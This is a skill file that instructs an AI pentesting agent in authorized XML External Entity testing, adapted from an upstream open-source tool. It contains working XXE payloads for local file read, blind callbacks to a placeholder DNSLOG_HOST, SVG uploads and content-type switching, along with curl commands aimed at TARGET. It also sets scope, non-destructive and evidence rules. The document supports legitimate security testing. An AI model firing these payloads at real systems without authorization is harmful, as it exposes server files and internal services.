---
name: attack-xxe
description: "Invoke this skill for authorized XML External Entity testing: identify XML/SOAP/SVG/DOCX parsing inputs, test in-band file read, confirm blind XXE with the operator dnslog platform, and bind baseline/proof evidence. Avoids DoS payloads and public OOB services."
license: AGPL-3.0-only
compatibility: "ARTEX adapted from CyberStrike"
---

> **ARTEX adaptation notice.** Adapted from CyberStrike's skill `attack-xxe`
> (`.cyberstrike/skill/attack-xxe/SKILL.md`, upstream commit `3687711a904bc931c1bdd8fe50c456c1133db1fd`).
> Source: https://github.com/CyberStrikeus/CyberStrike (AGPL-3.0-only;
> Copyright (C) 2026 Cyberstrike <https://cyberstrike.io/>). Changes: frontmatter reduced to
> fields ARTEX parses; local callback listener replaced with ARTEX `dnslog`; ARTEX evidence,
> scope and non-destructive rules added. See `../ATTRIBUTION-cyberstrike.md`.
>
> **ARTEX operating rules (override the source where they conflict)**
> - Stay inside the task's authorized scope and declared targets. Route requests through the task's
>   recording proxy/egress controls; respect the noise profile, impact budget and approval gates.
> - A lead is not a finding. Report only reproduced impact, bound to real recorded traffic
>   (`traffic_refs` with `baseline` and `proof` roles) and verbatim `evidence_quotes`;
>   `prove_goal` fails closed without verified evidence.
> - Out-of-band testing uses only the operator-configured `dnslog` platform. If `dnslog` is
>   unavailable, record the blocker and continue with in-band checks; never use public callback
>   services. Do not run "billion laughs" or other entity-expansion DoS payloads.
> - Read only harmless proof files (e.g. `/etc/hostname`, `win.ini`) — do not exfiltrate secrets
>   beyond what is needed to prove the vulnerability; redact in reports.

# XML External Entity (XXE) Injection — ARTEX adaptation

## Objective

Determine whether an XML parser resolves external entities, allowing local file read, SSRF, or
out-of-band interaction. Prove it with a captured response or an operator `dnslog` interaction.

## Phase 1: Identify XML processing points

Look for endpoints accepting:
- `Content-Type: application/xml` or `text/xml` (check captured requests with `traffic_search`)
- SOAP endpoints (`.asmx`, `.wsdl`, `?wsdl`)
- File uploads accepting SVG, DOCX, XLSX, XML-based formats
- RSS/Atom feed importers, SAML/SSO metadata processing, SVG/image processors
- JSON endpoints that may also accept XML when the Content-Type is switched

Capture a normal baseline request (valid XML or the normal JSON body) before testing.

## Phase 2: In-band XXE (file read)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<root>&xxe;</root>
```

Windows targets:
```xml
<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">
```

Send with curl (through the worker proxy), keeping the captured endpoint/headers:

```bash
curl -s -X POST "https://TARGET/api/xml" \
  -H "Content-Type: application/xml" \
  -H "Authorization: Bearer $TOKEN" \
  --data-binary @/tmp/xxe.xml
```

A response/error containing the file's contents proves the parser resolved the entity. Use a
harmless file whose exposure is not sensitive beyond proving the issue.

## Phase 3: Blind XXE with DNSLog

If the response does not echo entity content, test whether the parser makes outbound requests
using the `dnslog` tool to allocate a unique callback host:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://DNSLOG_HOST/xxe-probe">
  %xxe;
]>
<root>test</root>
```

Inject `DNSLOG_HOST` from the `dnslog` allocation, send the XML, then poll the same `dnslog`
platform for DNS/HTTP interactions. A callback proves the server fetched the external entity.
Record the interaction as a `tool_output` fact with the unique host, protocol, source IP and
timestamp.

Full file-exfiltration via an external DTD requires a server you control that hosts the DTD and
receives the exfiltrated data. `dnslog` provides callbacks, not arbitrary DTD hosting; if the
operator has not provided such a host, stop at the blind-callback proof (or use in-band file
read when available). Never substitute a public interactsh/request-bin service.

## Phase 4: XXE via file upload (SVG / DOCX)

SVG payload (upload as an image where SVG is accepted):

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&xxe;</text>
</svg>
```

For DOCX/XLSX, a ZIP-based document with an XML part (`[Content_Types].xml`, `word/document.xml`)
can be repacked with an external entity or `SYSTEM` reference. If the application later renders
or processes it server-side, capture the upload and the render/import response. Only upload to
authorized test accounts/objects.

## Phase 5: Content-Type manipulation

Some endpoints parse XML when the body looks like XML even though JSON is expected:

```bash
curl -s -X POST "https://TARGET/api/data" \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><root>&xxe;</root>'
```

Test parameter-entity variants one at a time; invalid XML error text can also reveal the parser.

## What constitutes a finding

| Finding | Severity | Proof |
|---------|----------|-------|
| Local file contents returned in response | Critical | Response body contains the file content (use a harmless proof file) |
| Out-of-band DNS/HTTP callback from the parser | High/Medium | `dnslog` interaction correlated to the injected entity host |
| SSRF via XXE (internal service response) | High | Captured response from the internal destination |
| Error-based file path disclosure only | Low | Error text reveals paths but no file contents |
| Entity-expansion denial of service | Out of scope | Do not test; record as out of scope |

## Evidence requirements (ARTEX)

1. **Baseline traffic**: normal XML/JSON request to the same endpoint captured in the recording
   proxy.
2. **Proof traffic**: the XXE request and the response containing file contents or internal
   data, captured through the proxy. For blind XXE, record DNSLog interaction details as a
   `tool_output` fact and note that proof is out-of-band.
3. Call `report_finding` with `vulnclass: "xxe"`, reproduced impact and `traffic_refs`
   (`baseline` / `proof`) for HTTP evidence. Add verbatim `evidence_quotes` from the bound proof
   response via `update_finding_report`.
4. Call `record_coverage` with `risk_area: "xxe"`, surface, actor, outcome and evidence ID.

## Tools available in ARTEX

- `curl`, Python stdlib, `zip`/`unzip` via `Bash` (requests through the recording proxy).
- `dnslog` — operator-configured callback allocation/polling for blind XXE.
- `traffic_search`, `traffic_get`, `traffic_blob`, `diff_identity`.
- `record_fact`, `record_coverage`, `report_finding`, `bind_finding_traffic`,
  `update_finding_report`, `ask_operator`.

## References

- [PortSwigger: XXE](https://portswigger.net/web-security/xxe)
- [OWASP: XML External Entity Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [OWASP WSTG: Testing for XML Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/07-Testing_for_XML_Injection)
